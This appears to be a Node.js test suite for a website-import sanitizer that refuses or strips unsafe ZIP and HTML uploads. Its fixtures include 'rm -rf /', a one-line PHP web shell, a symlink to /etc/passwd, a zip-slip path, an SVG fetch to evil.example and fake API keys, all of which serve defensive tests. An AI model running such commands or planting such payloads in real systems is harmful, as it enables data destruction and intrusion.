import test from 'node:test';
import assert from 'node:assert/strict';
import { prepareImport, findSiteRoot, fileProblem } from '../../lib/importProject.js';
import { readZip, writeZip } from '../../lib/zipKit.js';
import { rawZip, SYMLINK } from '../helpers/zipRaw.mjs';

const PAGE = '<!doctype html><html><head><meta name="viewport" content="width=device-width"><title>Cat Clicker</title></head><body><h1>Cats</h1><script src="app.js"></script></body></html>';
const PNG = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
const z = (entries) => rawZip(entries.map(([name, data]) => ({ name, data })));
const names = (r) => readZip(r.bundle).files.map((f) => f.path);
const reasons = (r) => Object.fromEntries(r.skipped.map((s) => [s.path, s.reason]));

test('a plain static site at the top of the ZIP imports; the bundle is a clean re-pack with the title taken from the page', () => {
    const r = prepareImport({ zip: z([['index.html', PAGE], ['app.js', 'document.title = "x";'], ['style.css', 'a{}'], ['logo.png', PNG]]) });
    assert.equal(r.ok, true, JSON.stringify(r));
    assert.deepEqual(names(r), ['index.html', 'app.js', 'logo.png', 'style.css']);
    assert.equal(r.title, 'Cat Clicker');
    assert.deepEqual(r.warnings, []);
});

test('GitHub-style download (one wrapper folder) and build folders are found', () => {
    assert.equal(prepareImport({ zip: z([['repo-main/index.html', PAGE], ['repo-main/app.js', 'x=1'], ['repo-main/README.md', '# hi']]) }).siteRoot, 'repo-main/');
    const dist = prepareImport({ zip: z([['repo-main/package.json', '{}'], ['repo-main/dist/index.html', PAGE], ['repo-main/dist/app.js', 'x=1']]) });
    assert.equal(dist.ok, true); assert.equal(dist.siteRoot, 'repo-main/dist/'); assert.deepEqual(names(dist), ['index.html', 'app.js']);
    assert.deepEqual(findSiteRoot(['a/b/index.html']), []);
});

test('an unbuilt framework project (Vite/React source) is refused with a specific message; with a built dist folder it imports the dist', () => {
    const src = '<!doctype html><html><body><div id="root"></div><script type="module" src="/src/main.tsx"></script></body></html>';
    const r = prepareImport({ zip: z([['index.html', src], ['package.json', '{}'], ['src/main.tsx', 'x']]) });
    assert.equal(r.ok, false); assert.equal(r.code, 'framework_source'); assert.equal(r.status, 422);
    const both = prepareImport({ zip: z([['index.html', src], ['dist/index.html', PAGE], ['dist/app.js', 'x=1']]) });
    assert.equal(both.ok, true); assert.equal(both.siteRoot, 'dist/');
});

test('no index.html anywhere is a clear refusal', () => {
    const r = prepareImport({ zip: z([['about.html', PAGE], ['app.js', 'x']]) });
    assert.deepEqual([r.ok, r.code, r.status], [false, 'no_index_html', 422]);
});

test('dangerous and junk files are stripped and listed: scripts, executables, dot-files, node_modules, source, symlinks', () => {
    const r = prepareImport({ zip: rawZip([
        { name: 'index.html', data: PAGE }, { name: 'app.js', data: 'x=1' },
        { name: 'run.sh', data: 'rm -rf /' }, { name: 'api.php', data: '<?php system($_GET[0]);' }, { name: 'setup.exe', data: 'MZ' }, { name: 'server.py', data: 'x' },
        { name: '.env', data: 'KEY=1' }, { name: '.htaccess', data: 'x' }, { name: '__MACOSX/._index.html', data: 'x' }, { name: '.DS_Store', data: 'x' },
        { name: 'node_modules/a/index.js', data: 'x' }, { name: 'src/App.tsx', data: 'x' }, { name: 'link.html', data: '/etc/passwd', ...SYMLINK },
    ]) });
    assert.equal(r.ok, true, JSON.stringify(r));
    assert.deepEqual(names(r), ['index.html', 'app.js']);
    const why = reasons(r);
    assert.equal(why['run.sh'], 'file_type_not_allowed'); assert.equal(why['api.php'], 'file_type_not_allowed'); assert.equal(why['setup.exe'], 'file_type_not_allowed'); assert.equal(why['server.py'], 'file_type_not_allowed');
    assert.equal(why['.env'], 'hidden_file'); assert.equal(why['.htaccess'], 'hidden_file'); assert.equal(why['__MACOSX/._index.html'], 'junk_folder'); assert.equal(why['node_modules/a/index.js'], 'junk_folder');
    assert.equal(why['src/App.tsx'], 'file_type_not_allowed'); assert.equal(why['link.html'], 'symlink');
});

test('content sniffing: a file whose bytes do not match its extension is dropped (an HTML page named .png, a PNG named .js)', () => {
    const r = prepareImport({ zip: z([['index.html', PAGE], ['evil.png', '<script>alert(1)</script>'], ['fake.js', Buffer.concat([Buffer.from([0]), PNG])], ['ok.png', PNG], ['f.woff2', 'not a font'], ['bad.svg', '<html><script>1</script></html>'], ['good.svg', '<svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>'], ['x.json', '{not json']]) });
    assert.equal(r.ok, true, JSON.stringify(r));
    assert.deepEqual(names(r).sort(), ['good.svg', 'index.html', 'ok.png']);
    const why = reasons(r);
    assert.equal(why['evil.png'], 'content_mismatch'); assert.equal(why['fake.js'], 'binary_content'); assert.equal(why['f.woff2'], 'content_mismatch'); assert.equal(why['bad.svg'], 'content_mismatch'); assert.equal(why['x.json'], 'invalid_json');
});

test('the secrets / outside-request scan blocks: a hard-coded key, a call to an outside host, an outside script, a private address', () => {
    const KEY = 'sk-' + 'a1B2c3D4e5F6g7H8i9J0k1L2';
    const cases = {
        hardcoded_secret: `<script>const k = "${KEY}";</script>`,
        external_request: '<script>fetch("https://api.example.com/data")</script>',
        unverifiable_request: '<script>fetch(url)</script>',
        external_script: '<script src="https://cdn.example.com/lib.js"></script>',
        private_request: '<script>fetch("http://192.168.1.5/admin")</script>',
    };
    for (const [kind, body] of Object.entries(cases)) {
        const r = prepareImport({ html: `<!doctype html><html><head><meta name="viewport" content="x"></head><body>${body}</body></html>` });
        assert.equal(r.ok, false, kind); assert.equal(r.code, 'scan_failed'); assert.equal(r.status, 422);
        assert.ok(r.findings.some((f) => f.kind === kind), `${kind}: ${JSON.stringify(r.findings)}`);
        assert.ok(!JSON.stringify(r).includes(KEY), 'the secret is never echoed');
    }
});

test('the scan also reads other .js files, SVG and CSS in the ZIP, and reports the real file name', () => {
    const KEY = 'ghp_' + 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8';
    for (const [name, body] of [['js/app.js', `export const t = "${KEY}"`], ['art.svg', `<svg xmlns="x"><script>fetch("https://evil.example/x")</script></svg>`], ['site.css', `/* ${KEY} */`]]) {
        const r = prepareImport({ zip: z([['index.html', PAGE], [name, body]]) });
        assert.equal(r.ok, false, name);
        assert.ok(r.findings.every((f) => f.file === name), JSON.stringify(r.findings));
    }
});

test('calls to the platform proxy and relative files are fine; external images/fonts are warnings, not refusals', () => {
    const page = '<!doctype html><html><head><meta name="viewport" content="x"><link href="https://fonts.example/css" rel="stylesheet"></head><body><img src="img/missing.png"><script>fetch("data.json"); fetch("https://vibe-proxy.vibebuild.cc/x")</script></body></html>';
    const r = prepareImport({ zip: z([['index.html', page], ['data.json', '{"a":1}']]) });
    assert.equal(r.ok, true, JSON.stringify(r));
    assert.ok(r.warnings.includes('external_resources:1')); assert.ok(r.warnings.includes('missing_file:img/missing.png'));
});

test('pasted HTML: becomes a one-file project; empty / non-HTML / oversized is refused', () => {
    const r = prepareImport({ html: PAGE, title: '  My <b>page</b>  ' });
    assert.equal(r.ok, true); assert.deepEqual(names(r), ['index.html']); assert.equal(r.title, 'My page');
    assert.equal(prepareImport({ html: 'hello' }).code, 'no_index_html');
    assert.equal(prepareImport({ html: '' }).ok, false);
    assert.equal(prepareImport({ html: '<p>' + 'x'.repeat(1024 * 1024) }).code, 'html_too_large');
    assert.equal(prepareImport({}).code, 'bad_request');
});

test('hostile archives are refused with a stable code and the right status (nothing thrown)', () => {
    const cases = [
        ['zip-slip', rawZip([{ name: '../index.html', data: PAGE }]), 'unsafe_path', 400],
        ['not a zip', Buffer.from('hello world, this is not a zip file at all!!'), 'invalid_zip', 400],
        ['too big', Buffer.alloc(5 * 1024 * 1024 + 1), 'zip_too_large', 413],
        ['bomb', rawZip([{ name: 'index.html', data: PAGE }, { name: 'a.js', data: Buffer.alloc(2 * 1024 * 1024, 97) }]), 'suspicious_compression', 400],
        ['encrypted', rawZip([{ name: 'index.html', data: PAGE, flags: 1 }]), 'encrypted_entry', 400],
    ];
    for (const [name, buf, code, status] of cases) { const r = prepareImport({ zip: buf }); assert.deepEqual([name, r.ok, r.code, r.status], [name, false, code, status]); }
});

test('the stored bundle never contains an unsafe path or a link, whatever went in', () => {
    const r = prepareImport({ zip: rawZip([{ name: 'index.html', data: PAGE }, { name: 'a/b.css', data: 'a{}' }, { name: 'l.css', data: 'x', ...SYMLINK }]) });
    for (const p of names(r)) assert.ok(!p.includes('..') && !p.startsWith('/') && !p.includes('\\'), p);
    const raw = r.bundle; // the extension a stricter reader would also accept it
    assert.ok(readZip(raw).files.length === 2);
});

test('fileProblem: direct checks', () => {
    assert.equal(fileProblem('a.html', Buffer.from('<p>')), null);
    assert.equal(fileProblem('a.html', Buffer.alloc(0)), 'empty_file');
    assert.equal(fileProblem('.well-known/x.txt', Buffer.from('x')), 'hidden_file');
    assert.equal(fileProblem('Thumbs.db', Buffer.from('x')), 'junk_file');
});

// ---- run time on hostile input: every pattern, 1 MB, as a pasted page and as index.html in a ZIP
const MB = 1024 * 1024;
const rep = (s, n) => s.repeat(Math.ceil(n / s.length));
const HOSTILE = {
    'the word token repeated': rep('token', MB - 40),
    'token with spaces': rep('token  ', MB - 40),
    'unclosed href': `<a href="${'a'.repeat(MB - 60)}`,
    'unclosed src': `<img src='${'a'.repeat(MB - 60)}`,
    'repeated href quotes': rep('<a href="a', MB - 40),
    'repeated title opens': rep(' <title', MB - 40),
    'repeated script opens': rep(' <script', MB - 40),
    'repeated script src': rep('<script src=', MB - 40),
    'repeated framework-like scripts': rep('<script type="module" ', MB - 40),
    'fetch calls': rep('fetch(a);', MB - 40),
    'fetch with spaces': `fetch${' '.repeat(MB - 60)}`,
    'repeated key heads': rep('eyJ', MB - 40),
    'repeated sk-': rep('sk-', MB - 40),
    'src with external urls': rep('<img src="http://a.example/x">', MB - 40),
};
for (const [name, body] of Object.entries(HOSTILE)) {
    test(`1 MB of hostile text is checked in under 100 ms: ${name}`, () => {
        const page = `<!doctype html><html><head><title>x</title></head><body>${body}`.slice(0, MB - 1);
        // best of three: a busy machine (the whole suite runs in parallel) can slow one run, but not make a linear scan quadratic
        const best = (fn) => { let min = Infinity, last; for (let i = 0; i < 3; i++) { const t = process.hrtime.bigint(); last = fn(); min = Math.min(min, Number(process.hrtime.bigint() - t) / 1e6); } return { min, last }; };
        const pasteRun = best(() => prepareImport({ html: page })); const a = pasteRun.last; const paste = pasteRun.min;
        const zipBytes = rawZip([{ name: 'index.html', data: page }, { name: 'a.js', data: body.slice(0, MB) }, { name: 'a.json', data: body.slice(0, MB) }]);
        const zipRun = best(() => prepareImport({ zip: zipBytes })); const b = zipRun.last; const zipMs = zipRun.min;
        assert.ok(a.ok === true || a.code, name); assert.ok(b.ok === true || b.code, name);
        assert.ok(paste < 100, `${name} paste: ${paste.toFixed(0)} ms`);
        assert.ok(zipMs < 200, `${name} zip: ${zipMs.toFixed(0)} ms`);
    });
}

test('secrets are found in json, txt, md, xml and webmanifest files too, and reported with the real file name', () => {
    const KEY = 'sk-' + 'a1B2c3D4e5F6g7H8i9J0k1L2';
    for (const name of ['data.json', 'notes.txt', 'README.md', 'feed.xml', 'site.webmanifest']) {
        const body = name.endsWith('json') || name.endsWith('manifest') ? `{"k":"${KEY}"}` : `key: ${KEY}`;
        const r = prepareImport({ zip: z([['index.html', PAGE], [name, body]]) });
        assert.equal(r.ok, false, name); assert.equal(r.code, 'scan_failed');
        assert.deepEqual(r.findings.map((f) => [f.kind, f.file]), [['hardcoded_secret', name]], name);
    }
    assert.equal(prepareImport({ zip: z([['index.html', PAGE], ['notes.txt', 'fetch("https://example.com") is fine in prose']]) }).ok, true);
});

test('the refusal says it is a best-effort check, never that apps may not do something', () => {
    const r = prepareImport({ html: '<html><body><script>fetch("https://x.example/a")</script></body></html>' });
    assert.match(r.message, /best-effort/i); assert.match(r.message, /not a guarantee/i); assert.doesNotMatch(r.message, /may not/i);
});

test('a file and a folder with the same name are refused before anything is stored', () => {
    for (const entries of [[['index.html', PAGE], ['a.html', 'x'], ['a.html/b.css', 'a{}']], [['index.html', PAGE], ['A.html/b.css', 'a{}'], ['a.HTML', 'x']], [['index.html', PAGE], ['css', 'x'], ['css/app.css', 'a{}']]]) {
        const r = prepareImport({ zip: z(entries) });
        assert.deepEqual([r.ok, r.code, r.status], [false, 'path_conflict', 400]);
    }
});

test('platform files from a stranger are left out: vibe manifests, injected scripts, CLAUDE.md', () => {
    const r = prepareImport({ zip: z([['index.html', PAGE], ['vibe.manifest.json', '{}'], ['vibe.schema.json', '{}'], ['vibe.jobs.json', '[]'], ['vibe.js', 'x=1'], ['hooks.js', 'x=1'], ['pack.config.js', 'x=1'], ['js/CLAUDE.md', 'x'], ['CLAUDE.md', 'x'], ['js/hooks.js', 'y=2'], ['app.js', 'z=3']]) });
    assert.equal(r.ok, true, JSON.stringify(r));
    assert.deepEqual(names(r).sort(), ['app.js', 'index.html', 'js/hooks.js']);
    const why = reasons(r);
    for (const n of ['vibe.manifest.json', 'vibe.schema.json', 'vibe.jobs.json', 'vibe.js', 'hooks.js', 'pack.config.js', 'CLAUDE.md', 'js/CLAUDE.md']) assert.equal(why[n], 'reserved_file', n);
});
